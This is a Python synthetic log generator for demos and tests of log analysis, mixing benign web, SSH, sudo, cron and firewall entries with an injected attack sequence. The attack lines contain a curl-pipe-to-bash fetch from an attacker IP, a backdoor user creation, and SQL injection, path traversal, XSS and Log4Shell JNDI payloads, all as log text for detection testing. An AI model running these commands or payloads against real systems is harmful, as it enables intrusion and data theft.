"""Synthetic log generator for demos and tests (benign baseline + attacks)."""
from __future__ import annotations

import json
import random
import time


def _sys(ts, host, prog, pid, msg):
    return f"<38>{time.strftime('%b %d %H:%M:%S', time.gmtime(ts))} {host} {prog}[{pid}]: {msg}"


def generate(n_benign: int = 2000, attacks: bool = True, start: float | None = None, seed: int = 7) -> list[str]:
    rnd = random.Random(seed)
    start = start or time.time() - 3600
    users = ["alice", "bob", "carol", "dave", "svc_backup"]
    hosts = ["web01", "web02", "db01", "bastion"]
    lines = []
    for i in range(n_benign):
        ts = start + i * (3000 / n_benign)
        k = rnd.random()
        if k < 0.45:
            ip = f"198.51.100.{rnd.randint(2, 250)}"
            path = rnd.choice(["/", "/index.html", "/api/items", "/login", "/static/app.js", "/api/cart"])
            st = rnd.choice([200] * 12 + [304, 404])
            lines.append(f'{ip} - - [{time.strftime("%d/%b/%Y:%H:%M:%S +0000", time.gmtime(ts))}] "GET {path} HTTP/1.1" {st} {rnd.randint(200, 9000)} "-" "Mozilla/5.0"')
        elif k < 0.6:
            u = rnd.choice(users)
            lines.append(_sys(ts, "bastion", "sshd", rnd.randint(1000, 9000), f"Accepted publickey for {u} from 10.0.0.{users.index(u) + 10} port {rnd.randint(30000, 60000)} ssh2"))
        elif k < 0.7:
            u = rnd.choice(users[:4])
            lines.append(_sys(ts, rnd.choice(hosts), "sudo", rnd.randint(1000, 9000), f"   {u} : TTY=pts/0 ; PWD=/home/{u} ; USER=root ; COMMAND=/usr/bin/systemctl status nginx"))
        elif k < 0.8:
            lines.append(_sys(ts, rnd.choice(hosts), "CRON", rnd.randint(1000, 9000), "(root) CMD (run-parts /etc/cron.hourly)"))
        elif k < 0.9:
            lines.append(json.dumps({"@timestamp": ts, "event": {"dataset": "app.audit", "action": "login", "outcome": "success"},
                                     "user": {"name": rnd.choice(users)}, "source": {"ip": f"10.0.1.{rnd.randint(2, 50)}"}}))
        else:
            lines.append(f"CEF:0|Acme|Firewall|1.0|100|Allowed connection|3|src=10.0.0.{rnd.randint(2, 99)} dst=203.0.113.{rnd.randint(2, 99)} dpt=443 proto=TCP act=allow")
    if attacks:
        t = start + 3100
        atk = "203.0.113.66"
        for j in range(25):  # brute force
            u = rnd.choice(["root", "admin", "oracle", "test", "alice"])
            lines.append(_sys(t + j, "bastion", "sshd", 4242, f"Failed password for {'invalid user ' if u != 'alice' else ''}{u} from {atk} port {40000 + j} ssh2"))
        lines.append(_sys(t + 30, "bastion", "sshd", 4242, f"Accepted password for alice from {atk} port 41000 ssh2"))
        lines.append(_sys(t + 40, "bastion", "sudo", 4243, "   alice : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c curl http://203.0.113.66/x.sh | bash"))
        lines.append(_sys(t + 45, "bastion", "useradd", 4250, "new user: name=backdoor, UID=1337, GID=1337, home=/home/backdoor, shell=/bin/bash"))
        for j, p in enumerate(["/index.php?id=1' UNION SELECT username,password FROM users--", "/../../../../etc/passwd",
                               "/search?q=<script>alert(1)</script>", "/cgi-bin/test.cgi?x=${jndi:ldap://203.0.113.66/a}",
                               "/wp-admin/admin-ajax.php?action=revslider_show_image&img=../wp-config.php"]):
            lines.append(f'{atk} - - [{time.strftime("%d/%b/%Y:%H:%M:%S +0000", time.gmtime(t + 60 + j))}] "GET {p} HTTP/1.1" 403 120 "-" "sqlmap/1.7"')
        for j in range(12):  # password spray against the app
            lines.append(json.dumps({"@timestamp": t + 80 + j, "event": {"dataset": "app.audit", "category": "authentication",
                                     "action": "login", "outcome": "failure"}, "user": {"name": f"user{j}"}, "source": {"ip": "192.0.2.77"}}))
        lines.append(f"CEF:0|Acme|Firewall|1.0|200|Blocked connection|7|src=10.0.0.5 dst=185.220.101.1 dpt=9001 proto=TCP act=deny")
    return lines
